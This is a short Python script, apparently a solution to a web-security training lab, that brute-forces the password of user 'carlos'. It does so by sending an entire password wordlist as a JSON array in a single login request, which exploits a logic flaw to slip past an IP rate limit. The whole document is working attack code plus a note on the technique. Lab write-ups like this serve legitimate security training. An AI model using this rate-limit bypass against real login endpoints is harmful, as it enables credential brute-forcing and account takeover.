"""
Task: Job is to bruteforce carlos user password but with IP rate limit enabled.
Description: The script converts the passwords.txt into a single array of passwords and sents the array in payload, because of the logic flaw the 
server allows multiple passwors in single requests and tries to attempt all the passwords and still count as one request.

Note: When sending multiple passwords or usernames as input in single request instead of data field in post function use json field for payload.
"""

import requests

session = requests.session()
url = 'https://0a930053038765b2888122df002b00d7.web-security-academy.net/login'


with open('./credentials/passwords.txt') as f:
    passwords = [line.strip() for line in f if line.strip()]
    payload ={
        'username': 'carlos',
        'password': passwords
        }
    
    response = requests.post(url, json=payload)
    print(response.text)